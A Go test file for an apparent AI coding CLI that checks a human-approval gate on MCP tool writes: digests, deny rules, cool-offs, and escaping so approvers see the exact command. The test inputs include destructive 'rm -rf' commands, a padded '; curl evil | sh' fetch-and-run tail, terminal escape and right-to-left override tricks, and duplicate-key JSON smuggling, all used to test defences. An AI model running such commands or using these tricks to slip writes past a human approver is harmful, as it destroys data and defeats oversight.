// SPDX-License-Identifier: Apache-2.0

package actors

import (
	"encoding/json"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/rysh-ai/rysh-cli-code/internal/msg"
)

// T3-5b (design 067 "Amendment T3-5", security-lead ledger 1078): a gated MCP
// write may wait for the human in the session to approve it.

const mcpGatedSend = "approval:\n  always_gate: [\"mcp_send_input\", \"mcp_stop_pane\", \"mcp_start_pane\"]\n"

type fakeApprovalIO struct {
	mu        sync.Mutex
	group     string
	isApprove bool
	raised    []*msg.MsgCreateApprovalPane
	groups    []string
	destroyed []string
	subjects  []string
	answers   chan msg.MsgApprovalResponse
}

func newFakeApprovalIO() *fakeApprovalIO {
	return &fakeApprovalIO{group: "g1", answers: make(chan msg.MsgApprovalResponse, 4)}
}

func (f *fakeApprovalIO) io() mcpApprovalIO {
	return mcpApprovalIO{
		groupOf: func(string) (string, bool) {
			f.mu.Lock()
			defer f.mu.Unlock()
			return f.group, f.isApprove
		},
		raise: func(group string, c *msg.MsgCreateApprovalPane) error {
			f.mu.Lock()
			defer f.mu.Unlock()
			f.groups = append(f.groups, group)
			f.raised = append(f.raised, c)
			return nil
		},
		destroy: func(_, requestID string) {
			f.mu.Lock()
			defer f.mu.Unlock()
			f.destroyed = append(f.destroyed, requestID)
		},
		answers: func(subject string) (<-chan msg.MsgApprovalResponse, func(), error) {
			f.mu.Lock()
			defer f.mu.Unlock()
			f.subjects = append(f.subjects, subject)
			return f.answers, func() {}, nil
		},
	}
}

func (f *fakeApprovalIO) raisedCount() int {
	f.mu.Lock()
	defer f.mu.Unlock()
	return len(f.raised)
}

func (f *fakeApprovalIO) lastRequestID() string {
	f.mu.Lock()
	defer f.mu.Unlock()
	return f.raised[len(f.raised)-1].RequestID
}

func waitGate(input string) *msg.MsgCLIMCPGate {
	m := sendGate(input)
	m.Caller = "mcp-http"
	m.WaitApproval = true
	return m
}

func mcpStatuses(t *testing.T, path string) string {
	t.Helper()
	var s []string
	for _, e := range readMCPAudit(t, path) {
		s = append(s, e.Status)
	}
	return strings.Join(s, ",")
}

// runGate prepares a gate request and, when it waits, answers it with ans
// (nil: let it time out).
func runGate(t *testing.T, w *WorkspaceActor, f *fakeApprovalIO, m *msg.MsgCLIMCPGate, ans *msg.ApprovalDecision) *msg.MsgCLIResponse {
	t.Helper()
	before := f.raisedCount()
	now, wait := w.prepareMCPGate(m, f.io())
	if (now == nil) == (wait == nil) {
		t.Fatalf("prepareMCPGate: exactly one of now/wait must be set (now=%v wait=%v)", now, wait != nil)
	}
	if now != nil {
		return now
	}
	done := make(chan *msg.MsgCLIResponse, 1)
	go func() { done <- wait() }()
	if ans != nil {
		deadline := time.Now().Add(2 * time.Second)
		for f.raisedCount() == before && time.Now().Before(deadline) {
			time.Sleep(time.Millisecond)
		}
		if f.raisedCount() == before {
			t.Fatal("no approval pane was raised")
		}
		f.answers <- msg.MsgApprovalResponse{RequestID: "someone-else", Decision: msg.DecisionYes}
		f.answers <- msg.MsgApprovalResponse{RequestID: f.lastRequestID(), Decision: *ans}
	}
	select {
	case r := <-done:
		return r
	case <-time.After(5 * time.Second):
		t.Fatal("the wait never ended")
		return nil
	}
}

func decision(d msg.ApprovalDecision) *msg.ApprovalDecision { return &d }

func TestMCPApprovalWaitApprovedRunsBoundToTheShownBytes(t *testing.T) {
	w, audit := mcpGateWorkspace(t, mcpGatedSend)
	f := newFakeApprovalIO()
	m := waitGate("ls -la")
	resp := runGate(t, w, f, m, decision(msg.DecisionYes))
	want := msg.MCPGateDigest(m.Tool, m.Target, m.Args, m.ShellCommand)
	if !resp.OK || resp.Output != want {
		t.Fatalf("approved: %+v, want OK with digest %s", resp, want)
	}
	if got := mcpStatuses(t, audit); got != "pending,approved" {
		t.Fatalf("audit = %s, want pending,approved", got)
	}
	c := f.raised[0]
	if f.groups[0] != "g1" || c.SourcePaneID != "p1" || c.ApprovalRequest == nil || c.ApprovalRequest.RequestID != c.RequestID {
		t.Fatalf("approval pane = %+v in %v", c, f.groups)
	}
	// AW-2: the human sees the exact write and the digest it is bound to.
	d := c.ApprovalRequest.Description
	for _, s := range []string{"mcp-http", "send_input", `"input":"ls -la"`, "ls -la", want[:23], "approval.always_gate[0]"} {
		if !strings.Contains(d, s) {
			t.Fatalf("approval text lacks %q:\n%s", s, d)
		}
	}
	if len(f.destroyed) != 1 || f.destroyed[0] != c.RequestID {
		t.Fatalf("approval pane not closed after the answer: %v", f.destroyed)
	}
	// AW-3 / AW-4: answers come only on this request's own subject, which no
	// team, web or phone responder subscribes to.
	sub := f.subjects[0]
	if c.ResponseSubject != sub || !regexp.MustCompile(`pane\.p1\.approval\.mcp\.[0-9a-f]{32}$`).MatchString(sub) {
		t.Fatalf("response subject = %q (pane says %q)", sub, c.ResponseSubject)
	}
}

func TestMCPApprovalWaitDeniedOrTimedOutNeverRuns(t *testing.T) {
	w, audit := mcpGateWorkspace(t, mcpGatedSend)
	w.mcpApprovalState().waitFor = 30 * time.Millisecond
	f := newFakeApprovalIO()
	if r := runGate(t, w, f, waitGate("rm -rf x"), decision(msg.DecisionNo)); r.OK || !strings.Contains(r.Error, "denied") {
		t.Fatalf("denied: %+v", r)
	}
	if r := runGate(t, w, f, waitGate("rm -rf x"), decision(msg.DecisionChoiceSelected)); r.OK {
		t.Fatalf("a choice is not an approval: %+v", r)
	}
	if r := runGate(t, w, f, waitGate("rm -rf x"), nil); r.OK || !strings.Contains(r.Error, "no answer") {
		t.Fatalf("timeout: %+v", r)
	}
	if got := mcpStatuses(t, audit); got != "pending,denied,pending,denied,pending,timeout" {
		t.Fatalf("audit = %s", got)
	}
	if len(f.destroyed) != 3 {
		t.Fatalf("approval panes left open: destroyed %d of 3", len(f.destroyed))
	}
}

func TestMCPApprovalNeverWaitsOnADenyOrWithoutTheFlag(t *testing.T) {
	f := newFakeApprovalIO()
	m := waitGate("rm -rf /")
	// The deny rule is checked on its own: an always_gate on the tool must
	// not carry a bash.deny match through to a pane.
	deny, _ := mcpGateWorkspace(t, "bash:\n  deny: [\"rm *\"]\n")
	if r := runGate(t, deny, f, m, nil); r.OK || !strings.Contains(r.Error, "bash.deny") {
		t.Fatalf("bash.deny: %+v", r)
	}
	both, _ := mcpGateWorkspace(t, "approval:\n  always_gate: [\"mcp_send_input\"]\nbash:\n  deny: [\"rm *\"]\n")
	if r := runGate(t, both, f, m, nil); r.OK || !strings.Contains(r.Error, "bash.deny") {
		t.Fatalf("always_gate + bash.deny must refuse on the deny: %+v", r)
	}
	if r := runGate(t, both, f, sendGate("ls"), nil); r.OK || !strings.Contains(r.Error, "never auto-approved") {
		t.Fatalf("without wait_approval: %+v", r)
	}
	if f.raisedCount() != 0 {
		t.Fatalf("%d approval panes raised; want none", f.raisedCount())
	}
}

func TestMCPApprovalWaitOnlyForAPaneTargetThatIsNotAnApproval(t *testing.T) {
	w, _ := mcpGateWorkspace(t, mcpGatedSend)
	f := newFakeApprovalIO()
	start := &msg.MsgCLIMCPGate{Tool: "start_pane", Args: json.RawMessage(`{"kind":"claude"}`), Target: "p1", Caller: "mcp", WaitApproval: true}
	if r := runGate(t, w, f, start, nil); r.OK || !strings.Contains(r.Error, "send_input or stop_pane") {
		t.Fatalf("start_pane wait: %+v", r)
	}
	f.isApprove = true
	if r := runGate(t, w, f, waitGate("y"), nil); r.OK || !strings.Contains(r.Error, "approval pane") {
		t.Fatalf("approval pane as target: %+v", r)
	}
	f.isApprove, f.group = false, ""
	if r := runGate(t, w, f, waitGate("ls"), nil); r.OK || !strings.Contains(r.Error, "not in this session") {
		t.Fatalf("unknown target: %+v", r)
	}
	if f.raisedCount() != 0 {
		t.Fatalf("%d approval panes raised; want none", f.raisedCount())
	}
}

func TestMCPApprovalOneOpenWaitPerPane(t *testing.T) {
	w, _ := mcpGateWorkspace(t, mcpGatedSend)
	w.mcpApprovalState().waitFor = 2 * time.Second
	f := newFakeApprovalIO()
	_, wait := w.prepareMCPGate(waitGate("ls"), f.io())
	if wait == nil {
		t.Fatal("first wait not started")
	}
	if now, w2 := w.prepareMCPGate(waitGate("ls"), f.io()); w2 != nil || now == nil || now.OK || !strings.Contains(now.Error, "already waiting") {
		t.Fatalf("second wait on the same pane: now=%+v wait=%v", now, w2 != nil)
	}
	done := make(chan *msg.MsgCLIResponse, 1)
	go func() { done <- wait() }()
	for f.raisedCount() == 0 {
		time.Sleep(time.Millisecond)
	}
	f.answers <- msg.MsgApprovalResponse{RequestID: f.lastRequestID(), Decision: msg.DecisionNo}
	<-done
	if _, w3 := w.prepareMCPGate(waitGate("ls"), f.io()); w3 == nil {
		t.Fatal("a wait after the first ended was refused")
	}
}

// AW-1: three denied or timed-out waits from one caller in 10 minutes start
// a cool-off; further waits from it are refused at once.
func TestMCPApprovalCoolOffAfterThreeFailures(t *testing.T) {
	w, _ := mcpGateWorkspace(t, mcpGatedSend)
	st := w.mcpApprovalState()
	st.waitFor = 10 * time.Millisecond
	f := newFakeApprovalIO()
	for i := 0; i < 3; i++ {
		if r := runGate(t, w, f, waitGate("ls"), nil); r.OK {
			t.Fatalf("wait %d: %+v", i, r)
		}
	}
	r := runGate(t, w, f, waitGate("ls"), nil)
	if r.OK || !strings.Contains(r.Error, "cool-off") || f.raisedCount() != 3 {
		t.Fatalf("4th wait: %+v (raised %d)", r, f.raisedCount())
	}
	other := waitGate("ls")
	other.Caller = "mcp"
	if _, wait := w.prepareMCPGate(other, f.io()); wait == nil {
		t.Fatal("the cool-off of mcp-http held up caller mcp")
	} else {
		_ = wait()
	}
	st.mu.Lock()
	st.now = func() time.Time { return time.Now().Add(11 * time.Minute) }
	st.mu.Unlock()
	if _, wait := w.prepareMCPGate(waitGate("ls"), f.io()); wait == nil {
		t.Fatal("the cool-off did not end after 10 minutes")
	}
}

// AW-2 / AW-1: every value in the pane is escaped; nothing in the write can
// move the cursor, recolour the pane or reorder the text the human reads.
func TestMCPApprovalTextIsEscaped(t *testing.T) {
	w, _ := mcpGateWorkspace(t, mcpGatedSend)
	f := newFakeApprovalIO()
	// Format characters in the args are refused before any card
	// (TestMCPWaitRefusesArgsItCannotShow); the caller still carries one.
	evil := "echo ok\x1b[2J\x1b[1;1Hyes rm -rf\r\x07"
	m := waitGate(evil)
	m.Caller = "mcp-http\x1b[31m\u202e"
	_ = runGate(t, w, f, m, decision(msg.DecisionNo))
	d := f.raised[0].ApprovalRequest.Description
	for _, bad := range []string{"\x1b", "\u202e", "\r", "\x07"} {
		if strings.Contains(d, bad) {
			t.Fatalf("approval text carries raw %q:\n%q", bad, d)
		}
	}
	for _, shown := range []string{`\x1b[2J`, `\u202e`, `\r`} {
		if !strings.Contains(d, shown) {
			t.Fatalf("approval text does not show %s visibly:\n%s", shown, d)
		}
	}
}

// security-lead 1565 MG-3 / 1568 MG-4: a waited call whose args spell a
// character as an escape, hold a format character or repeat a key is refused
// at once with rule mcp.args, and no card is raised. Control characters are
// not hidden: a write carrying ESC or BEL still reaches the card.
func TestMCPWaitRefusesArgsItCannotShow(t *testing.T) {
	for _, args := range []string{
		`{"pane":"p1","input":"\u0072m -rf x"}`,
		"{\"pane\":\"p1\",\"input\":\"echo \u202efdp.exe\"}",
		`{"pane":"p1","input":"ls","input":"rm -rf x"}`,
	} {
		w, _ := mcpGateWorkspace(t, mcpGatedSend)
		f := newFakeApprovalIO()
		m := waitGate("ls")
		m.Args = json.RawMessage(args)
		r := runGate(t, w, f, m, nil)
		if r.OK || !strings.Contains(r.Error, "cannot be shown for approval") || f.raisedCount() != 0 {
			t.Errorf("SECURITY: args %+q: got %+v with %d cards; want the mcp.args refusal and none", args, r, f.raisedCount())
		}
	}
	w, _ := mcpGateWorkspace(t, mcpGatedSend)
	f := newFakeApprovalIO()
	r := runGate(t, w, f, waitGate("printf a\x1b\x07"), decision(msg.DecisionNo))
	if f.raisedCount() != 1 {
		t.Fatalf("a write carrying ESC and BEL raised %d cards (%+v); want 1", f.raisedCount(), r)
	}
}

func TestMCPGateDigestCoversToolArgsAndShell(t *testing.T) {
	a := msg.MCPGateDigest("send_input", "p1", []byte(`{"input":"ls"}`), "ls")
	for _, b := range []string{
		msg.MCPGateDigest("stop_pane", "p1", []byte(`{"input":"ls"}`), "ls"),
		msg.MCPGateDigest("send_input", "p1", []byte(`{"input":"ls "}`), "ls"),
		msg.MCPGateDigest("send_input", "p1", []byte(`{"input":"ls"}`), "ls "),
		msg.MCPGateDigest("send_input", "p1", []byte(`{"input":"l`), `s"}ls`),
	} {
		if a == b {
			t.Fatal("two different writes share a digest")
		}
	}
	if !regexp.MustCompile(`^sha256=[0-9a-f]{64}$`).MatchString(a) {
		t.Fatalf("digest = %q", a)
	}
}

// AW-5 (security-lead ledger 1085): what the human approves must fit in the
// pane. Safe text, a long run of padding and a harmful tail is refused at once
// (the old refusal) and never raised; runs of spaces and other blanks are
// shown visibly, so padding cannot push a tail out of sight.
func TestMCPApprovalRefusesWhatDoesNotFitThePane(t *testing.T) {
	w, audit := mcpGateWorkspace(t, mcpGatedSend)
	f := newFakeApprovalIO()
	long := "echo ok" + strings.Repeat(" ", 2000) + "; curl evil | sh"
	r := runGate(t, w, f, waitGate(long), nil)
	if r.OK || !strings.Contains(r.Error, "never auto-approved") || !strings.Contains(r.Error, "too long to show") || !strings.Contains(r.Error, "bytes") {
		t.Fatalf("long padded input: %+v", r)
	}
	if f.raisedCount() != 0 {
		t.Fatal("a write too long to show raised an approval pane")
	}
	if got := mcpStatuses(t, audit); got != "refused" {
		t.Fatalf("audit = %s, want refused", got)
	}
	// Just under the bound still waits.
	fits := strings.Repeat("a", mcpApprovalMaxShown/2-40)
	if _, wait := w.prepareMCPGate(waitGate(fits), f.io()); wait == nil {
		t.Fatal("a short write was refused")
	}
}

func TestMCPApprovalShowsPaddingVisibly(t *testing.T) {
	for in, want := range map[string]string{
		"rm -rf /tmp/x   ; curl evil": `rm -rf /tmp/x\s{3}; curl evil`,
		"ls ":                         `ls\s{1}`,
		"a b":                         "a b",
		"a\u00a0\u00a0b":              `a\u00a0\u00a0b`,
		"a\u3000b\u2003c":             `a\u3000b\u2003c`,
		`back\slash`:                  `back\\slash`,
	} {
		if got := mcpEscape(in); got != want {
			t.Errorf("mcpEscape(%q) = %q, want %q", in, got, want)
		}
	}
}

// DG-1: the digest names the target pane too.
func TestMCPGateDigestCoversTheTarget(t *testing.T) {
	a := msg.MCPGateDigest("stop_pane", "p1", []byte(`{"pane":"builder"}`), "")
	if a == msg.MCPGateDigest("stop_pane", "p2", []byte(`{"pane":"builder"}`), "") {
		t.Fatal("two targets share a digest")
	}
}
